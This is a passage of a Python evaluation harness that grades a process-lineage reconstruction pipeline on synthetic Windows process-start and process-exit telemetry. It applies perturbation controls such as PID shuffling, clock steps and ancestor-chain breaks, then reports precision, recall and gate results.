    is a leaf, both are background, the baseline linked the child correctly, and no other process held the child's
    PID while the parent ran before the child (so the swap cannot make an impossible overlap)."""
    procs = world["procs"]
    pairs = []
    for host in world["hosts"]:
        for p in sorted(procs.values(), key=lambda q: q["start"]):
            if p["host"] != host or p["tag"] or len(p["children"]) != 1 or p["parent"] is None:
                continue
            gp = procs[p["parent"]]
            c = procs[p["children"][0]]
            if gp["end"] is not None or c["children"] or c["tag"] or base_pred.get(c["id"], ("",))[0] != p["id"]:
                continue
            if base_pred.get(p["id"], ("",))[0] != gp["id"]:
                continue   # a parent inside the cold-host window would change its own outcome when moved
            clash = [q for q in procs.values() if q["host"] == host and q["pid"] == c["pid"] and q["id"] != c["id"]
                     and q["start"] < c["start"] and (q["end"] is None or q["end"] > p["start"])]
            if clash or c["start"] - p["start"] < 2 * S:
                continue
            pairs.append((p["id"], c["id"]))
            break
    return pairs


def ctl_swap(records: list, pairs: list) -> list:
    out = _copy(records)
    idx = {(r["proc"], r["op"]): r for r in out}
    for p, c in pairs:
        rp, rc = idx[(p, "start")], idx[(c, "start")]
        rp["t"], rc["t"] = rc["t"], rp["t"]
    return out


def ctl_pid_shuffle(records: list, seed: int) -> list:
    """Each process of a host takes another process's PID (its start and exit carry it); children keep naming the
    old parent PID, so a child's ``ppid`` now points at whatever process holds that value."""
    out = _copy(records)
    rng = random.Random(seed * 31 + 5)
    for host in sorted({r["host"] for r in out}):
        procs = sorted({r["proc"]: r["pid"] for r in out if r["host"] == host}.items())
        pids = [pid for _p, pid in procs]
        rng.shuffle(pids)
        new = {p: pids[i] for i, (p, _old) in enumerate(procs)}
        for r in out:
            if r["host"] == host:
                r["pid"] = new[r["proc"]]
    return out


def ctl_pid_compress_overlap(records: list) -> list:
    """Modulo remap (reported only): two LIVE processes can end up on one PID, which no real host produces."""
    out = _copy(records)
    f = lambda v: None if v is None else 4 * (1 + (v // 4) % COMPRESS_VALUES)  # noqa: E731
    for r in out:
        r["pid"], r["ppid"] = f(r["pid"]), f(r["ppid"])
    return out


def ctl_pid_compress(world: dict, records: list) -> tuple:
    """Re-allocate every process's PID from ``COMPRESS_VALUES`` values per host in start order, the most recently
    freed value first (the harshest legitimate reuse), using each process's REAL end (an unaudited host still frees
    the PID). A child's ``ppid`` names its real parent's new PID. More live processes than values spill to fresh values
    (counted). Returns (records, spills)."""
    procs = world["procs"]
    new: dict = {}
    spills = 0
    for host in world["hosts"]:
        free = [4 * (k + 1) for k in range(COMPRESS_VALUES)][::-1]
        busy: list = []   # (end, pid)
        extra = 4 * (COMPRESS_VALUES + 1)
        for p in sorted((q for q in procs.values() if q["host"] == host), key=lambda q: (q["start"], q["id"])):
            busy.sort()
            while busy and busy[0][0] < p["start"]:
                free.append(busy.pop(0)[1])      # most recently freed value goes on top
            if free:
                pid = free.pop()
            else:
                pid, extra, spills = extra, extra + 4, spills + 1
            new[p["id"]] = pid
            busy.append((p["end"] if p["end"] is not None else 10 ** 15, pid))
    out = _copy(records)
    for r in out:
        p = procs[r["proc"]]
        r["pid"] = new[p["id"]]
        if r["op"] == "start" and p["parent"] is not None:
            r["ppid"] = new[p["parent"]]
    return out, spills


def ctl_drop_exits(records: list) -> list:
    return [dict(r) for r in records if r["op"] != "exit"]


def ctl_drop_starts(records: list, seed: int) -> tuple:
    rng = random.Random(seed * 37 + 11)
    starts = sorted(r["proc"] for r in records if r["op"] == "start")
    dropped = set(rng.sample(starts, int(len(starts) * DROP_START_FRACTION)))
    return [dict(r) for r in records if not (r["op"] == "start" and r["proc"] in dropped)], dropped


def jitter_delivery(records: list, level_s: int, seed: int) -> Callable:
    rng = random.Random(seed * 41 + level_s)
    key = {r["seq"]: r["t"] + rng.randint(0, level_s * S) for r in sorted(records, key=lambda r: r["seq"])}
    return lambda r: (key[r["seq"]], r["seq"])


def ctl_clock_step(records: list, host: str, at: int, back_ms: int = 30 * S) -> list:
    out = _copy(records)
    for r in out:
        if r["host"] == host and r["t"] >= at:
            r["orig_t"] = r["t"]
            r["t"] -= back_ms
    return out


def ctl_cross_host(records: list, src: str, dst: str) -> list:
    out = _copy(records)
    for r in records:
        if r["host"] == src:
            q = dict(r)
            q["stream"], q["host"], q["shipper"] = "copy", dst, COPY_SHIPPER
            out.append(q)
    for i, r in enumerate(sorted(out, key=lambda r: (r["t"], r["stream"], r["seq"]))):
        r["seq"] = i
    return out


def ctl_chain_break(world: dict, records: list, kind: str) -> tuple:
    """ancestor_chain (a) ``delete``: drop the start of ``c2`` in every ``ops`` storyline; (b) ``rename``: give
    ``c3`` a wrong ParentProcessName. Returns (records, broken process keys)."""
    out = _copy(records)
    broken = set()
    for s in world["storylines"]:
        if s["template"] != "ops":
            continue
        if kind == "delete":
            broken.add(s["procs"]["c2"])
        else:
            broken.add(s["procs"]["c3"])
    if kind == "delete":
        out = [r for r in out if not (r["op"] == "start" and r["proc"] in broken)]
    else:
        for r in out:
            if r["op"] == "start" and r["proc"] in broken:
                r["parent_image"] = IMG["conhost"]
    return out, frozenset(broken)


# ---------------------------------------------------------------------------
# The measurement
# ---------------------------------------------------------------------------
def _outcomes(pred: dict) -> dict:
    return {k: (v[0], v[1]) for k, v in pred.items()}


def _pooled_precision(t: dict) -> float:
    return t["precision"]["value"] or 0.0


def measure(seed: int = 7, minutes: int = 90, world: Optional[dict] = None) -> dict:
    """Baseline + every control. The returned dict is the ``reconstructed_links`` artifact section."""
    world = world or build(seed, minutes)
    recs = world["records"]
    ws8 = ws8_module()
    base_run = run_pipeline(recs)
    base_t = grade_tracker(world, recs, base_run)
    base_links, base_graphs = correlate(base_run["alerts"], ws8)
    base_a = grade_ancestors(world, recs, base_run, base_links)
    nc = {"baseline": never_causal(base_links, base_graphs, ws8)}
    controls: dict = {}
    base_p = _pooled_precision(base_t)

    # mirror
    r = ctl_mirror(recs)
    t = grade_tracker(world, r, run_pipeline(r))
    controls["mirror"] = {"ok": t["emitted"] <= MIRROR_MAX_FRACTION * base_t["emitted"],
                          "emitted": t["emitted"], "baseline_emitted": base_t["emitted"],
                          "precision": t["precision"]["value"]}
    # swap
    pairs = pick_swap_pairs(world, recs, base_run["pred"])
    r = ctl_swap(recs, pairs)
    run = run_pipeline(r)
    swapped_children = {c for _p, c in pairs}
    linked_pairs = [c for p, c in pairs if run["pred"].get(c, ("",))[0] == p]
    base_o, o = _outcomes(base_run["pred"]), _outcomes(run["pred"])
    changed = sorted(k for k in set(base_o) | set(o) if k not in swapped_children and base_o.get(k) != o.get(k))
    controls["swap"] = {"ok": bool(pairs) and len(pairs) == len(world["hosts"]) and not linked_pairs and not changed,
                        "pairs": [list(x) for x in pairs], "still_linked": linked_pairs, "others_changed": changed[:10],
                        "n_others_changed": len(changed)}
    # shift_1h
    r = ctl_shift(recs)
    run = run_pipeline(r)
    links, graphs = correlate(run["alerts"], ws8)
    same_links = sorted((x["from_event_id"], x["to_event_id"], x["hops"], x["grade"]) for x in links) == sorted(
        (x["from_event_id"], x["to_event_id"], x["hops"], x["grade"]) for x in base_links)
    controls["shift_1h"] = {"ok": _outcomes(run["pred"]) == base_o and same_links,
                            "outcomes_identical": _outcomes(run["pred"]) == base_o, "ws8_links_identical": same_links}
    nc["shift_1h"] = never_causal(links, graphs, ws8)
    # pid_shuffle
    r = ctl_pid_shuffle(recs, seed)
    t = grade_tracker(world, r, run_pipeline(r))
    controls["pid_shuffle"] = {"ok": _pooled_precision(t) <= SHUFFLE_COLLAPSE_FRACTION * base_p,
                               "precision": t["precision"]["value"], "emitted": t["emitted"],
                               "baseline_precision": base_t["precision"]["value"]}
    # pid_compress (gating) and pid_compress_overlap (reported)
    r, spills = ctl_pid_compress(world, recs)
    run = run_pipeline(r)
    t = grade_tracker(world, r, run)
    g = gate(t, True)["cells"]
    graded = [c for c in g.values() if c["verdict"] != "insufficient_n"]
    controls["pid_compress"] = {"ok": bool(graded) and all(c["verdict"] == "pass" for c in graded),
                                "cells": g, "spills": spills, "rejects": _rejects(run),
                                "distinct_pids": len({q["pid"] for q in r})}
    r = ctl_pid_compress_overlap(recs)
    run = run_pipeline(r)
    t = grade_tracker(world, r, run)
    controls["pid_compress_overlap"] = {"ok": None, "reported": True, "cells": gate(t, True)["cells"],
                                        "rejects": _rejects(run),
                                        "note": "two live holders of one PID: no real host produces this state"}
    # drop_exits
    r = ctl_drop_exits(recs)
    t = grade_tracker(world, r, run_pipeline(r))
    tracked = t["cells"].get(f"{FAMILY}/lifetime_tracked", {}).get("n", 0)
    controls["drop_exits"] = {"ok": tracked == 0 and t["emitted"] > 0, "tracked_links": tracked,
                              "precision": t["precision"]["value"],
                              "precision_delta": None if t["precision"]["value"] is None else
                              round(t["precision"]["value"] - base_p, 4)}
    # drop_parent_starts
    r, _dropped = ctl_drop_starts(recs, seed)
    run = run_pipeline(r)
    t = grade_tracker(world, r, run)
    present = {_pkey(q) for q in recs if q["op"] == "start"}
    full = [k for k in base_run["seen"] if (_truth_parent(world, k) or "") in present]
    hit = sum(1 for k in full if run["pred"].get(k, ("",))[0] == _truth_parent(world, k))
    rec_full = _rate(hit, len(full))
    controls["drop_parent_starts"] = {
        "ok": (rec_full["value"] or 0) < (base_t["recall"]["value"] or 0)
        and _pooled_precision(t) >= base_p - PRECISION_TOLERANCE,
        "recall_vs_baseline_gradable": rec_full["value"], "baseline_recall": base_t["recall"]["value"],
        "recall_own_gradable": t["recall"]["value"], "precision": t["precision"]["value"],
        "baseline_precision": base_t["precision"]["value"], "wrong_links": t["emitted"] - t["precision"]["k"],
        "cells": {k: {"n": v["n"], "precision": v["precision"]["value"]} for k, v in t["cells"].items()}}
    # arrival_jitter (reported)
    levels = {}
    for lv in JITTER_LEVELS_S:
        run = run_pipeline(recs, delivery=jitter_delivery(recs, lv, seed))
        t = grade_tracker(world, recs, run)
        lb = (t["precision"]["wilson95"] or (None,))[0]
        levels[f"{lv}s"] = {"precision": t["precision"]["value"], "precision_lb": None if lb is None else round(lb, 4),
                            "recall": t["recall"]["value"], "emitted": t["emitted"],
                            "clock_steps": run["metrics"][-1].get("lineage_clock_step_total")}
    holds = [lv for lv in JITTER_LEVELS_S if levels[f"{lv}s"]["emitted"] >= MIN_N
             and (levels[f"{lv}s"]["precision_lb"] or 0) >= MIN_PRECISION_LB]
    controls["arrival_jitter"] = {"ok": None, "reported": True, "levels": levels,
                                  "holds_at_s": max(holds) if holds else None,
                                  "note": "reported, not gated (proposal 6.3): the claim names the jitter it holds at"}
    # state_loss
    mid = T0 + world["minutes"] * MIN // 2
    run = run_pipeline(recs, restart_at=mid)
    t = grade_tracker(world, recs, run)
    early = sorted(k for k in run["pred"] if world["procs"][k]["start"] >= mid
                   and world["procs"][k]["start"] < run["warm"].get(("orig", _host_of(world, k)), mid) + LAG_GUARD_MS)
    controls["state_loss"] = {"ok": not early and _pooled_precision(t) >= base_p - PRECISION_TOLERANCE,
                              "links_inside_lag_guard": early[:10], "precision": t["precision"]["value"],
                              "recall": t["recall"]["value"]}
    # clock_step
    host = world["hosts"][0]
    r = ctl_clock_step(recs, host, mid)
    run = run_pipeline(r, delivery=lambda q: (q.get("orig_t", q["t"]), q["seq"]))
    procs = world["procs"]
    across = sorted(k for k, v in run["pred"].items() if procs[k]["host"] == host and v[0] in procs
                    and procs[v[0]]["start"] < mid <= procs[k]["start"])
    steps = run["metrics"][-1].get("lineage_clock_step_total") or 0
    controls["clock_step"] = {"ok": not across and steps >= 1, "links_across_step": across[:10], "clock_steps": steps}
    # cross_host (observed scope gates; asserted is reported)
    src, dst = world["hosts"][0], world["hosts"][1]
    r = ctl_cross_host(recs, src, dst)
    res = {}
    for scope, auth in (("observed", True), ("asserted", False)):
        run = run_pipeline(r, auth=auth)
        cross = sorted(k for k, v in run["pred"].items() if (k.startswith("copy:")) != (str(v[0]).startswith("copy:")))
        res[scope] = {"cross_stream_links": len(cross), "examples": cross[:5]}
    controls["cross_host"] = {"ok": res["observed"]["cross_stream_links"] == 0, **res,
                              "note": "asserted scope (no per-sender token) cannot tell the two streams apart: "
                                      "reported, the S2 limit"}
    # ancestor_chain
    ac = {}
    for kind, tag in (("delete", "a"), ("rename", "b")):
        r, broken = ctl_chain_break(world, recs, kind)
        run = run_pipeline(r)
        links, graphs = correlate(run["alerts"], ws8)
        a = grade_ancestors(world, r, run, links, broken)
        past = _links_past(world, a["emitted_pairs"], broken)
        ac[tag] = {"ok": not past, "links_past_broken_hop": past[:10], "broken": len(broken)}
        nc[f"ancestor_chain_{tag}"] = never_causal(links, graphs, ws8)
    ac["c"] = check_hop_cap(world, base_a["emitted_pairs"])
    ac["d"] = check_nearest(world, base_a["emitted_pairs"])
    controls["ancestor_chain"] = {"ok": all(v["ok"] for v in ac.values()), **ac}
    # alert-level B3 order controls
    controls.update(alert_order_controls(base_run["alerts"], base_links, ws8, nc))
    controls["never_causal"] = {"ok": all(v["ok"] for v in nc.values()), "runs": nc}

    gating = [k for k, v in controls.items() if v.get("ok") is not None]
    controls_ok = all(controls[k]["ok"] for k in gating)
    return {
        "note": "ADR-012 S13 reconstructed process links; SYNTHETIC builder-authored 4688/4689 telemetry (truth = the "
                "builder's process tree); a pass is a synthetic grade, not a real-capture grade",
        "seed": seed, "minutes": world["minutes"], "hosts": world["hosts"],
        "records": {"starts": sum(r["op"] == "start" for r in recs), "exits": sum(r["op"] == "exit" for r in recs)},
        "tracker": base_t, "ancestors": {k: v for k, v in base_a.items() if k != "emitted_pairs"},
        "rejects": _rejects(base_run),
        "controls": controls, "gating_controls": gating, "controls_failed": [k for k in gating if not controls[k]["ok"]],
        "gate": gate(base_t, controls_ok),
        "not_run": {"real_capture": "proposal 6.1 Sysmon-paired RD1 / B7 grading: not run here (NOT TESTED)",
                    "optc_scale": "proposal 6.2: later, owner answer 9"},
    }


def _rejects(run: dict) -> dict:
    m = run["metrics"][-1]
    return {k: v for k, v in sorted(m.items()) if k.startswith("lineage_")}


def _links_past(world: dict, pairs: list, broken: frozenset) -> list:
    """Emitted (ancestor, child) pairs whose REAL chain passes a broken process strictly between them (or IS the
    broken process as the child: a child whose own record was tampered)."""
    out = []
    for f, t in pairs:
        if not f or not t:
            continue
        cur, inter = t, []
        for _ in range(MAX_HOPS + 1):
            par = _truth_parent(world, cur)
            if par is None or par == f:
                break
            inter.append(par)
            cur = par
        if any(p in broken for p in inter) or t in broken:
            out.append((f, t))
    return out


def check_hop_cap(world: dict, pairs: list) -> dict:
    """ancestor_chain (c): no link to the child 9 hops below its alerted ancestor; the 8-hop one is counted."""
    nine = {s["procs"]["sc"] for s in world["storylines"] if s["template"] == "ransom"}
    eight = {s["procs"]["vss"] for s in world["storylines"] if s["template"] == "ransom"}
    to_nine = [p for p in pairs if p[1] in nine]
    return {"ok": not to_nine, "links_to_9_hop_child": to_nine, "links_to_8_hop_child": sum(p[1] in eight for p in pairs)}


def check_nearest(world: dict, pairs: list) -> dict:
    """ancestor_chain (d): in ``macro`` the child ``nu`` has alerted ancestors at 1 hop (``p1``) and 2 hops (``c1``),
    ``cu`` at 2 (``p1``) and 3 (``c1``): only the nearer may be linked."""
    far, near = [], 0
    for s in world["storylines"]:
        if s["template"] != "macro":
            continue
        pr = s["procs"]
        far += [p for p in pairs if p in ((pr["c1"], pr["nu"]), (pr["c1"], pr["cu"]))]
        near += sum(p == (pr["p1"], pr["nu"]) for p in pairs)
    return {"ok": not far and near > 0, "farther_links": far, "nearer_links": near}


def alert_order_controls(alerts: list, base_links: list, ws8, nc: dict) -> dict:
    """B3 on the alert time ws8 reads (link_order_controls' mirror / shift and a one-link swap)."""
    import link_order_controls as loc  # noqa: PLC0415
    ident = lambda ls: sorted((x["from_event_id"], x["to_event_id"]) for x in ls if x.get("basis") == BASIS)  # noqa: E731
    out = {}
    m_alerts, _ = loc.mirror_times(alerts)
    links, graphs = correlate(m_alerts, ws8)
    nc["alert_mirror"] = never_causal(links, graphs, ws8)
    base_fwd = {(x["from_event_id"], x["to_event_id"]) for x in base_links if x.get("order") == "forward"}
    still_fwd = sorted(p for p in base_fwd if any((x["from_event_id"], x["to_event_id"]) == p and x.get("order") == "forward"
                                                  for x in links))
    out["alert_mirror"] = {"ok": ident(links) == ident(base_links) and not still_fwd and bool(base_fwd),
                           "links_identical": ident(links) == ident(base_links), "still_forward": still_fwd[:5],
                           "orders": dict(Counter(x.get("order") for x in links))}
    s_alerts, _ = loc.shift_times(alerts)
    links, graphs = correlate(s_alerts, ws8)
    nc["alert_shift_1h"] = never_causal(links, graphs, ws8)
    key = lambda ls: sorted((x["from_event_id"], x["to_event_id"], x.get("order"), x.get("hops"), x.get("grade"))  # noqa: E731
                            for x in ls)
    out["alert_shift_1h"] = {"ok": key(links) == key(base_links), "identical": key(links) == key(base_links)}
    target = sorted((x["from_event_id"], x["to_event_id"]) for x in base_links if x.get("order") == "forward")
    if not target:
        out["alert_swap"] = {"ok": False, "reason": "no forward baseline link to swap"}
        return out
    f, t = target[0]
    sw = copy.deepcopy(alerts)
    tf = next(a["time"] for a in sw if a.get("event_ids", [None])[0] == f)
    tt = next(a["time"] for a in sw if a.get("event_ids", [None])[0] == t)
    for a in sw:
        if a.get("event_ids", [None])[0] == f:
            a["time"] = tt
        elif a.get("event_ids", [None])[0] == t:
            a["time"] = tf
    links, graphs = correlate(sw, ws8)
    nc["alert_swap"] = never_causal(links, graphs, ws8)
    got = [x.get("order") for x in links if (x["from_event_id"], x["to_event_id"]) == (f, t)]
    out["alert_swap"] = {"ok": got == ["conflict"], "pair": [f, t], "order_after_swap": got}
    return out


def summary_line(res: dict) -> str:
    g = res["gate"]["cells"]
    cells = " ".join(f"{k}={v['verdict']}(n={v['n']},p={v['precision']},lb={v['precision_lb']})" for k, v in g.items())
    return (f"reconstructed: {cells}; recall={res['tracker']['recall']['value']} "
            f"coverage={res['tracker']['coverage']['value']}; ancestors p={res['ancestors']['precision']['value']} "
            f"r={res['ancestors']['recall']['value']} by_hop="
            f"{ {b: v['value'] for b, v in res['ancestors']['by_hop'].items()} }; controls_failed={res['controls_failed']}")


if __name__ == "__main__":
    import json
    import time
    t0 = time.time()
    out = measure()
    print(summary_line(out))
    if len(sys.argv) > 1:  # optional: write the full section (a scratch path; the lane artifact is scenario_matrix's)
        Path(sys.argv[1]).write_text(json.dumps(out, indent=1, default=str), encoding="utf-8", newline="\n")
    print(f"elapsed {time.time() - t0:.1f}s")
